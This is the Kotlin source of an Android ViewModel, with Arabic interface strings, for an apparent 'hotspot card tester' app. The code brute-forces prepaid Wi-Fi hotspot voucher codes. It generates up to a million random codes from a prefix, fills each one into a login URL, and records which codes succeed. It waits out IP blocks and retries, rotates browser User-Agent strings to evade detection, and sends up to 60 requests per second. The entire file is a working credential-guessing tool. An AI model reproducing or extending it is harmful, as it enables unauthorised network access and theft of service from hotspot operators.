package com.hotspot.cardtester.state

import android.app.Application
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.os.Build
import androidx.core.app.NotificationCompat
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.lifecycle.AndroidViewModel
import androidx.lifecycle.viewModelScope
import com.hotspot.cardtester.model.LiveLogEntry
import com.hotspot.cardtester.model.OperationEntry
import com.hotspot.cardtester.model.OperationType
import com.hotspot.cardtester.model.ResultKind
import com.hotspot.cardtester.net.HttpEngine
import com.hotspot.cardtester.net.HttpResult
import com.hotspot.cardtester.util.Placeholder
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.NonCancellable
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.delay
import kotlinx.coroutines.ensureActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import kotlin.math.roundToInt
import kotlin.random.Random

/**
 * Shared state between the two screens + the real test runner.
 *
 * Cycle (strictly sequential, one card at a time):
 *   1. generate the next random card (`PREFIX#######` — no separator; the digits after the prefix are random),
 *   2. replace the `@...@` / `/CARD/` placeholder in the Login URL with that value,
 *   3. send the Login request and record a Login event,
 *   4. on Login success → replace the placeholder in the Logout URL and send the Logout request
 *      (same card value, session cookie kept in memory), then record a Logout event,
 *   5. repeat until the group ends or the user stops the run manually.
 *
 * If the server blocks the IP (HTTP 403 / 429) the runner waits and retries the same card
 * until the block is lifted, then resumes from that exact card.
 */
class LabController(application: Application) : AndroidViewModel(application) {

    private val prefs get() = getApplication<Application>().getSharedPreferences(PREFS, Context.MODE_PRIVATE)

    // ─── Connection settings (all start empty — no demo/placeholder data) ───
    private var _loginUrl by mutableStateOf("")
    val loginUrl: String get() = _loginUrl

    private var _logoutUrl by mutableStateOf("")
    val logoutUrl: String get() = _logoutUrl

    private var _cardLength by mutableStateOf(0)
    val cardLength: Int get() = _cardLength

    private var _cardPrefix by mutableStateOf("")
    val cardPrefix: String get() = _cardPrefix

    private var _requiredCards by mutableStateOf(0)
    val requiredCards: Int get() = _requiredCards

    private var _preventDuplicates by mutableStateOf(true)
    val preventDuplicates: Boolean get() = _preventDuplicates

    private var _userAgentEnabled by mutableStateOf(false)
    val userAgentEnabled: Boolean get() = _userAgentEnabled

    private var _requestsPerSecond by mutableStateOf(0)
    val requestsPerSecond: Int get() = _requestsPerSecond

    private var _originalCard by mutableStateOf("")
    val originalCard: String get() = _originalCard

    private var _verifying by mutableStateOf(false)
    val verifying: Boolean get() = _verifying

    private var _connectionStatus by mutableStateOf("idle")
    val connectionStatus: String get() = _connectionStatus

    // ─── Appearance / language / browser ───
    private var _themeMode by mutableStateOf("system")
    val themeMode: String get() = _themeMode

    private var _language by mutableStateOf("ar")
    val language: String get() = _language

    private var _lastBrowserUrl by mutableStateOf("")
    val lastBrowserUrl: String get() = _lastBrowserUrl

    // ─── Run state ───
    private var _running by mutableStateOf(false)
    val running: Boolean get() = _running

    private var _paused by mutableStateOf(false)
    val paused: Boolean get() = _paused

    private var _elapsedSec by mutableStateOf(0)
    val elapsedSec: Int get() = _elapsedSec
    val elapsedText: String
        get() = "%02d:%02d:%02d".format(_elapsedSec / 3600, (_elapsedSec % 3600) / 60, _elapsedSec % 60)

    private var _currentCard by mutableStateOf("—")
    val currentCard: String get() = _currentCard

    private var _runStatus by mutableStateOf("متوقف")
    val runStatus: String get() = _runStatus

    val successOps: Int get() = operations.count { it.kind == ResultKind.Success }
    val failedOps: Int get() = operations.count { it.kind != ResultKind.Success }

    private var _processedCards by mutableStateOf(0)
    val processedCards: Int get() = _processedCards

    private var _totalCards by mutableStateOf(0)
    val totalCards: Int get() = _totalCards

    init {
        _loginUrl = prefs.getString(KEY_LOGIN_URL, "") ?: ""
        _logoutUrl = prefs.getString(KEY_LOGOUT_URL, "") ?: ""
        _cardLength = prefs.getInt(KEY_CARD_LENGTH, 0)
        _cardPrefix = prefs.getString(KEY_CARD_PREFIX, "") ?: ""
        _requiredCards = prefs.getInt(KEY_REQUIRED_CARDS, 0)
        _requestsPerSecond = prefs.getInt(KEY_SPEED, 0)
        _preventDuplicates = prefs.getBoolean(KEY_PREVENT_DUP, true)
        _userAgentEnabled = prefs.getBoolean(KEY_USER_AGENT, false)
        _originalCard = prefs.getString(KEY_ORIGINAL_CARD, "") ?: ""
        _themeMode = prefs.getString(KEY_THEME_MODE, "system") ?: "system"
        _language = prefs.getString(KEY_LANGUAGE, "ar") ?: "ar"
        _lastBrowserUrl = prefs.getString(KEY_BROWSER_URL, "") ?: ""
        _processedCards = prefs.getInt(KEY_PROCESSED_CARDS, 0)
        _totalCards = prefs.getInt(KEY_TOTAL_CARDS, 0)
        loadOperations()
    }

    private var _waitingForUnblock by mutableStateOf(false)
    val waitingForUnblock: Boolean get() = _waitingForUnblock

    private var _waitAttempt by mutableStateOf(0)
    val waitAttempt: Int get() = _waitAttempt

    private var _waitSeconds by mutableStateOf(0)
    val waitSeconds: Int get() = _waitSeconds

    val progress: Float
        get() = if (_totalCards <= 0) 0f else (_processedCards.toFloat() / _totalCards).coerceIn(0f, 1f)

    val progressPercent: Int
        get() = (progress * 100).roundToInt()

    /** One-shot message for the UI (snackbar), cleared after it is shown. */
    var message by mutableStateOf<String?>(null)
        private set

    /** Newest first, capped at 5 entries. */
    val liveLog = mutableStateListOf<LiveLogEntry>()

    /** Newest first, one row per Login or Logout request of the current/last run. */
    val operations = mutableStateListOf<OperationEntry>()

    private var opSeq = 0
    private var runJob: Job? = null
    private var lastRandomIndex = 0L
    private var lastRandomKey: String? = null

    @Volatile
    private var engine: HttpEngine? = null

    /** Interval between requests derived from requests-per-second (never milliseconds). */
    val intervalMs: Int
        get() = if (_requestsPerSecond <= 0) 0 else (1000.0 / _requestsPerSecond).roundToInt()

    fun setLoginUrl(v: String) {
        _loginUrl = v
        prefs.edit().putString(KEY_LOGIN_URL, v).apply()
    }

    fun setLogoutUrl(v: String) {
        _logoutUrl = v
        prefs.edit().putString(KEY_LOGOUT_URL, v).apply()
    }

    fun setCardLength(v: Int) {
        _cardLength = v
        prefs.edit().putInt(KEY_CARD_LENGTH, v).apply()
    }

    fun setCardPrefix(v: String) {
        // Card prefix: digits only (up to 5 digits).
        _cardPrefix = v.filter { it.isDigit() }.take(5)
        prefs.edit().putString(KEY_CARD_PREFIX, _cardPrefix).apply()
    }

    fun setRequiredCards(v: Int) {
        _requiredCards = v
        prefs.edit().putInt(KEY_REQUIRED_CARDS, v).apply()
    }

    fun setPreventDuplicates(v: Boolean) {
        _preventDuplicates = v
        prefs.edit().putBoolean(KEY_PREVENT_DUP, v).apply()
    }

    fun setUserAgentEnabled(v: Boolean) {
        _userAgentEnabled = v
        prefs.edit().putBoolean(KEY_USER_AGENT, v).apply()
    }

    fun setSpeed(v: Int) {
        _requestsPerSecond = v
        prefs.edit().putInt(KEY_SPEED, v).apply()
    }

    fun setOriginalCard(v: String) {
        _originalCard = v
        prefs.edit().putString(KEY_ORIGINAL_CARD, v).apply()
    }

    fun setThemeMode(v: String) {
        _themeMode = v
        prefs.edit().putString(KEY_THEME_MODE, v).apply()
    }

    fun setLanguage(v: String) {
        _language = v
        prefs.edit().putString(KEY_LANGUAGE, v).apply()
    }

    fun setLastBrowserUrl(v: String) {
        _lastBrowserUrl = v
        prefs.edit().putString(KEY_BROWSER_URL, v).apply()
    }

    fun postMessage(text: String) {
        message = text
    }

    fun clearMessage() {
        message = null
    }

    fun toggleRun() {
        if (_running) stop() else start()
    }

    fun pause() {
        if (_running && !_paused) {
            _paused = true
            _runStatus = "متوقف مؤقتاً"
        }
    }

    fun resume() {
        if (_running && _paused) {
            _paused = false
            _runStatus = "يعمل"
        }
    }

    fun clearSessionLog() {
        operations.clear()
        liveLog.clear()
    }

    /**
     * Sends a single Login request using the user-provided original card,
     * to verify that the connection/settings work before starting the full run.
     */
    fun verifyConnection() {
        if (_running || _verifying) return
        val template = _loginUrl.trim()
        if (template.isEmpty() || !Placeholder.isValidHttpUrl(template) || !Placeholder.contains(template)) {
            message = "أدخل رابط تسجيل الدخول مع متغير أولاً"
            return
        }
        val card = _originalCard.trim()
        if (card.isEmpty()) {
            message = "أدخل الكرت الأصلي"
            return
        }
        _verifying = true
        _connectionStatus = "verifying"
        viewModelScope.launch {
            try {
                val url = Placeholder.replace(template, card)
                val eng = HttpEngine(CONNECT_TIMEOUT_MS, READ_TIMEOUT_MS)
                val result = withContext(Dispatchers.IO) { eng.execute(url, null) }
                val ok = result.error == null && result.code != null && result.code in 200..399
                recordEvent(OperationType.Login, card, template, result, ok)
                _connectionStatus = if (ok) "connected" else "failed"
                message = if (ok) "تم الدخول بنجاح — الاتصال يعمل" else "فشل الدخول — تحقق من الرابط/الكرت"
            } finally {
                saveOperations()
                _verifying = false
            }
        }
    }

    fun start() {
        if (_running) return
        val loginTemplate = _loginUrl.trim()
        val logoutTemplate = _logoutUrl.trim()
        if (loginTemplate.isEmpty()) {
            message = "أدخل رابط تسجيل الدخول"
            return
        }
        if (!Placeholder.isValidHttpUrl(loginTemplate)) {
            message = "رابط تسجيل الدخول غير صالح (يجب أن يبدأ بـ http:// أو https://)"
            return
        }
        if (!Placeholder.contains(loginTemplate)) {
            message = "ضع موضع المتغير بين @...@ في رابط الدخول (مثال: @CARD@)"
            return
        }
        // Logout URL is treated exactly like the Login URL.
        if (logoutTemplate.isEmpty()) {
            message = "أدخل رابط تسجيل الخروج"
            return
        }
        if (!Placeholder.isValidHttpUrl(logoutTemplate)) {
            message = "رابط تسجيل الخروج غير صالح (يجب أن يبدأ بـ http:// أو https://)"
            return
        }
        if (!Placeholder.contains(logoutTemplate)) {
            message = "ضع موضع المتغير بين @...@ في رابط الخروج (مثال: @CARD@)"
            return
        }
        if (_cardPrefix.trim().isEmpty()) {
            message = "أدخل بداية الكرت (أرقام فقط)"
            return
        }
        if (_cardPrefix.length !in 1..5) {
            message = "بداية الكرت يجب أن تكون من 1 إلى 5 خانات"
            return
        }
        if (_cardLength !in 6..16) {
            message = "أدخل طول رقم الكرت (من 6 إلى 16)"
            return
        }
        if (_cardLength <= _cardPrefix.length) {
            message = "طول الكرت يجب أن يكون أكبر من عدد خانات البادئة"
            return
        }
        if (_requiredCards !in 1..1_000_000) {
            message = "أدخل عدد الكروت المطلوبة (من 1 إلى 1000000)"
            return
        }
        if (_requestsPerSecond !in 1..60) {
            message = "أدخل سرعة الإرسال (من 1 إلى 60 طلب/ثانية)"
            return
        }
        val queue = generateQueue()
        if (queue.isEmpty()) {
            message = "لا توجد أرقام للاختبار"
            return
        }
        operations.clear()
        liveLog.clear()
        _processedCards = 0
        _totalCards = queue.size
        _waitingForUnblock = false
        _waitAttempt = 0
        _waitSeconds = 0
        _paused = false
        _elapsedSec = 0
        _currentCard = queue.first()
        _runStatus = "يعمل"
        opSeq = 0
        _running = true
        val eng = HttpEngine(CONNECT_TIMEOUT_MS, READ_TIMEOUT_MS)
        engine = eng
        viewModelScope.launch {
            while (_running) {
                delay(1000)
                if (!_paused) _elapsedSec++
            }
        }
        runJob = viewModelScope.launch {
            runQueue(queue, loginTemplate, logoutTemplate, eng)
        }
    }

    /** Stops the run manually (aborts the in-flight request or unblock wait immediately). */
    fun stop() {
        if (!_running) return
        engine?.cancelCurrent()
        runJob?.cancel()
    }

    override fun onCleared() {
        engine?.cancelCurrent()
        runJob?.cancel()
        saveOperations()
        prefs.edit()
            .putInt(KEY_PROCESSED_CARDS, _processedCards)
            .putInt(KEY_TOTAL_CARDS, _totalCards)
            .apply()
        super.onCleared()
    }

    // ───────────────────────── Random card generation ─────────────────────────

    /**
     * Builds the test group from the settings:
     *  - value = `PREFIXXXXXXXX` (no dash) where the digits after the prefix are random
     *  - random digit width = cardLength - prefix.length (e.g. prefix 22, length 9 → 7 random digits)
     *  - preventDuplicates ON  → random sequence continues after the last generated index
     *    (no repeats across runs), OFF → sequence restarts from index 0 on every run.
     */
    private fun generateQueue(): List<String> {
        val prefix = _cardPrefix.trim()
        val width = (_cardLength - prefix.length).coerceIn(1, 14)
        val count = _requiredCards.coerceIn(1, 1_000_000)

        val prefs = getApplication<Application>().getSharedPreferences(PREFS, Context.MODE_PRIVATE)
        val key = "rand_idx_${prefix}_$width"
        lastRandomKey = key
        var idx = if (_preventDuplicates) prefs.getLong(key, 0L) else 0L
        val seed = ("hotspot-$prefix-$width").hashCode().toLong()

        val out = ArrayList<String>(count)
        val seen = HashSet<String>()
        while (out.size < count) {
            idx++
            val rnd = Random(seed xor (idx * GOLDEN_GAMMA))
            val digits = StringBuilder(width)
            repeat(width) { digits.append(('0'..'9').random(rnd)) }
            val value = "$prefix$digits"
            if (!seen.add(value)) continue
            out.add(value)
        }
        lastRandomIndex = idx
        return out
    }

    private fun persistLastIndex() {
        // Always remember the last generated random index so turning "منع التكرار" back ON
        // never repeats cards that were already used while it was OFF.
        if (lastRandomKey == null || lastRandomIndex <= 0) return
        getApplication<Application>().getSharedPreferences(PREFS, Context.MODE_PRIVATE)
            .edit()
            .putLong(lastRandomKey!!, lastRandomIndex)
            .apply()
    }

    private fun saveOperations() {
        try {
            val arr = org.json.JSONArray()
            operations.take(2000).forEach { o ->
                val obj = org.json.JSONObject()
                obj.put("id", o.id)
                obj.put("group", o.group)
                obj.put("time", o.time)
                obj.put("kind", o.kind.name)
                obj.put("resultLabel", o.resultLabel)
                obj.put("httpCode", o.httpCode)
                obj.put("ms", o.ms)
                obj.put("length", o.length)
                obj.put("detail", o.detail)
                obj.put("card", o.card)
                obj.put("opType", o.opType.name)
                arr.put(obj)
            }
            getApplication<Application>().openFileOutput("operations.json", Context.MODE_PRIVATE).use { out ->
                out.write(arr.toString().toByteArray(Charsets.UTF_8))
            }
        } catch (_: Exception) {
        }
    }

    private fun loadOperations() {
        try {
            val file = getApplication<Application>().getFileStreamPath("operations.json")
            if (!file.exists()) return
            val text = getApplication<Application>().openFileInput("operations.json").bufferedReader().use { it.readText() }
            if (text.isBlank()) return
            val arr = org.json.JSONArray(text)
            val list = mutableListOf<OperationEntry>()
            for (i in 0 until arr.length()) {
                val o = arr.getJSONObject(i)
                list.add(
                    OperationEntry(
                        id = o.getInt("id"),
                        group = o.getString("group"),
                        time = o.getString("time"),
                        kind = ResultKind.valueOf(o.getString("kind")),
                        resultLabel = o.getString("resultLabel"),
                        httpCode = o.getString("httpCode"),
                        ms = o.getInt("ms"),
                        length = o.optInt("length", 0),
                        detail = o.getString("detail"),
                        card = o.getString("card"),
                        opType = OperationType.valueOf(o.getString("opType")),
                    )
                )
            }
            operations.clear()
            operations.addAll(list)
            liveLog.clear()
            operations.take(5).forEach { o ->
                liveLog.add(LiveLogEntry(o.card, o.kind, o.httpCode, o.ms, o.time, o.opType))
            }
            opSeq = operations.maxOfOrNull { it.id } ?: 0
        } catch (_: Exception) {
        }
    }

    // ───────────────────────── Test cycle ─────────────────────────

    private suspend fun runQueue(
        queue: List<String>,
        loginTemplate: String,
        logoutTemplate: String,
        eng: HttpEngine,
    ) {
        var stopReason = "اكتمل الاختبار: ${queue.size} عملية"
        try {
            val interval = (1000.0 / _requestsPerSecond.coerceIn(1, 60)).roundToInt().toLong()
            var lastRequestAt = 0L
            suspend fun rateLimit() {
                val wait = interval - (System.currentTimeMillis() - lastRequestAt)
                if (wait > 0) delay(wait)
                lastRequestAt = System.currentTimeMillis()
            }

            queue.forEachIndexed { cardIndex, card ->
                currentCoroutineContext().ensureActive()
                while (_paused) {
                    delay(100)
                    currentCoroutineContext().ensureActive()
                }
                _currentCard = card

                // Rotate User-Agent every 10 cards when enabled.
                val userAgent = if (_userAgentEnabled) {
                    USER_AGENTS[(cardIndex / 10) % USER_AGENTS.size]
                } else null

                // 1-2. Replace the placeholder in the Login URL with the current card value.
                val loginUrl = Placeholder.replace(loginTemplate, card)
                rateLimit()
                val login = executeWithUnblockWait(loginUrl, null, eng, OperationType.Login, card, userAgent)
                recordEvent(OperationType.Login, card, loginTemplate, login, loginOk(login))

                // 3. On Login success → send the Logout request (same value, in-memory cookie).
                if (loginOk(login)) {
                    val logoutUrl = Placeholder.replace(logoutTemplate, card)
                    val cookie = login.cookies.joinToString("; ").ifEmpty { null }
                    rateLimit()
                    val logout = executeWithUnblockWait(logoutUrl, cookie, eng, OperationType.Logout, card, userAgent)
                    recordEvent(OperationType.Logout, card, logoutTemplate, logout, logoutOk(logout))
                }

                _processedCards++
            }
        } catch (ce: CancellationException) {
            stopReason = "تم إيقاف الاختبار يدوياً"
            _runStatus = "متوقف"
            throw ce
        } finally {
            withContext(NonCancellable) {
                persistLastIndex()
                saveOperations()
                prefs.edit()
                    .putInt(KEY_PROCESSED_CARDS, _processedCards)
                    .putInt(KEY_TOTAL_CARDS, _totalCards)
                    .apply()
                _running = false
                _paused = false
                if (_runStatus == "يعمل" || _runStatus == "متوقف مؤقتاً") _runStatus = "مكتمل"
                _waitingForUnblock = false
                _waitAttempt = 0
                _waitSeconds = 0
                runJob = null
                engine = null
                message = stopReason
                if (_runStatus == "مكتمل") {
                    notifyRunFinished(
                        success = successOps,
                        failed = failedOps,
                    )
                }
            }
        }
    }

    /**
     * Sends one request; if the IP is blocked (HTTP 403 or 429) it records one warning,
     * waits with a growing backoff, and retries the SAME request until the block is lifted.
     */
    private suspend fun executeWithUnblockWait(
        url: String,
        cookie: String?,
        eng: HttpEngine,
        opType: OperationType,
        card: String,
        userAgent: String? = null,
    ): HttpResult {
        var attempt = 0
        while (true) {
            currentCoroutineContext().ensureActive()
            val result = withContext(Dispatchers.IO) { eng.execute(url, cookie, userAgent) }
            val code = result.code
            if (code == 403 || code == 429) {
                attempt++
                _waitingForUnblock = true
                _waitAttempt = attempt
                recordEvent(opType, card, url, result, false, blocked = true)
                val waitSec = (3 * attempt).coerceAtMost(60)
                for (s in waitSec downTo 1) {
                    _waitSeconds = s
                    delay(1000)
                }
                _waitingForUnblock = false
                continue
            }
            _waitingForUnblock = false
            _waitAttempt = 0
            _waitSeconds = 0
            return result
        }
    }

    private fun loginOk(r: HttpResult): Boolean =
        r.error == null && r.code != null && r.code in 200..399

    private fun logoutOk(r: HttpResult): Boolean =
        r.error == null && r.code != null && r.code in 200..399

    private fun recordEvent(
        opType: OperationType,
        card: String,
        template: String,
        result: HttpResult,
        ok: Boolean,
        blocked: Boolean = false,
    ) {
        val now = System.currentTimeMillis()
        val time = java.time.format.DateTimeFormatter.ofPattern("HH:mm:ss")
            .format(java.time.Instant.ofEpochMilli(now).atZone(java.time.ZoneId.systemDefault()))

        val kind: ResultKind
        val resultLabel: String
        when {
            blocked -> {
                kind = ResultKind.Warning
                resultLabel = "حظر IP"
            }
            ok && opType == OperationType.Login -> {
                kind = ResultKind.Success
                resultLabel = "تم الدخول"
            }
            ok -> {
                kind = ResultKind.Success
                resultLabel = "تم الخروج"
            }
            opType == OperationType.Logout -> {
                kind = ResultKind.Warning
                resultLabel = "فشل الخروج"
            }
            result.timeout -> {
                kind = ResultKind.Warning
                resultLabel = "مهلة"
            }
            result.error != null -> {
                kind = ResultKind.Warning
                resultLabel = "خطأ اتصال"
            }
            else -> {
                kind = ResultKind.Error
                resultLabel = "فاشلة"
            }
        }

        val httpLabel = result.code?.toString() ?: if (result.timeout) "TIMEOUT" else "ERR"
        val opName = if (opType == OperationType.Login) "Login" else "Logout"
        val detail = "GET ${Placeholder.endpointMasked(template)} • Card: $card • $opName: HTTP $httpLabel (${result.ms}ms)"

        val entry = OperationEntry(
            id = ++opSeq,
            group = _cardPrefix,
            time = time,
            kind = kind,
            resultLabel = resultLabel,
            httpCode = httpLabel,
            ms = result.ms,
            length = result.length,
            detail = detail,
            card = card,
            opType = opType,
        )
        operations.add(0, entry)
        liveLog.add(0, LiveLogEntry(card, kind, httpLabel, result.ms, time, opType))
        while (liveLog.size > 5) liveLog.removeAt(liveLog.lastIndex)
    }

    private fun notifyRunFinished(success: Int, failed: Int) {
        try {
            val ctx = getApplication<Application>()
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                nm.createNotificationChannel(
                    NotificationChannel(
                        CHANNEL_ID,
                        "Run results",
                        NotificationManager.IMPORTANCE_DEFAULT,
                    ),
                )
            }
            val launch = ctx.packageManager.getLaunchIntentForPackage(ctx.packageName)
            val pi = if (launch != null) {
                PendingIntent.getActivity(
                    ctx,
                    0,
                    launch,
                    PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE,
                )
            } else null
            val title = if (_language == "en") "Run finished" else "انتهى التنفيذ"
            val text = if (_language == "en") {
                "Success: $success · Failed: $failed"
            } else {
                "ناجح: $success · فاشل: $failed"
            }
            val notification = NotificationCompat.Builder(ctx, CHANNEL_ID)
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setContentTitle(title)
                .setContentText(text)
                .setAutoCancel(true)
                .apply { if (pi != null) setContentIntent(pi) }
                .build()
            nm.notify(NOTIF_ID, notification)
        } catch (_: Exception) {
        }
    }

    companion object {
        private const val CHANNEL_ID = "run_results"
        private const val NOTIF_ID = 1001
        val USER_AGENTS = listOf(
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (iPad; CPU OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 12; M2101K6G) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Linux; Android 11; Redmi Note 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.1.2 Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36",
        )
        private const val PREFS = "hotspot_prefs"
        private const val KEY_LOGIN_URL = "login_url"
        private const val KEY_LOGOUT_URL = "logout_url"
        private const val KEY_CARD_LENGTH = "card_length"
        private const val KEY_CARD_PREFIX = "card_prefix"
        private const val KEY_REQUIRED_CARDS = "required_cards"
        private const val KEY_SPEED = "speed"
        private const val KEY_PREVENT_DUP = "prevent_dup"
        private const val KEY_USER_AGENT = "user_agent"
        private const val KEY_ORIGINAL_CARD = "original_card"
        private const val KEY_THEME_MODE = "theme_mode"
        private const val KEY_LANGUAGE = "language"
        private const val KEY_BROWSER_URL = "browser_url"
        private const val KEY_PROCESSED_CARDS = "processed_cards"
        private const val KEY_TOTAL_CARDS = "total_cards"
        private const val CONNECT_TIMEOUT_MS = 5000
        private const val READ_TIMEOUT_MS = 5000
        private const val GOLDEN_GAMMA = -0x61C8864680B583EBL
    }
}
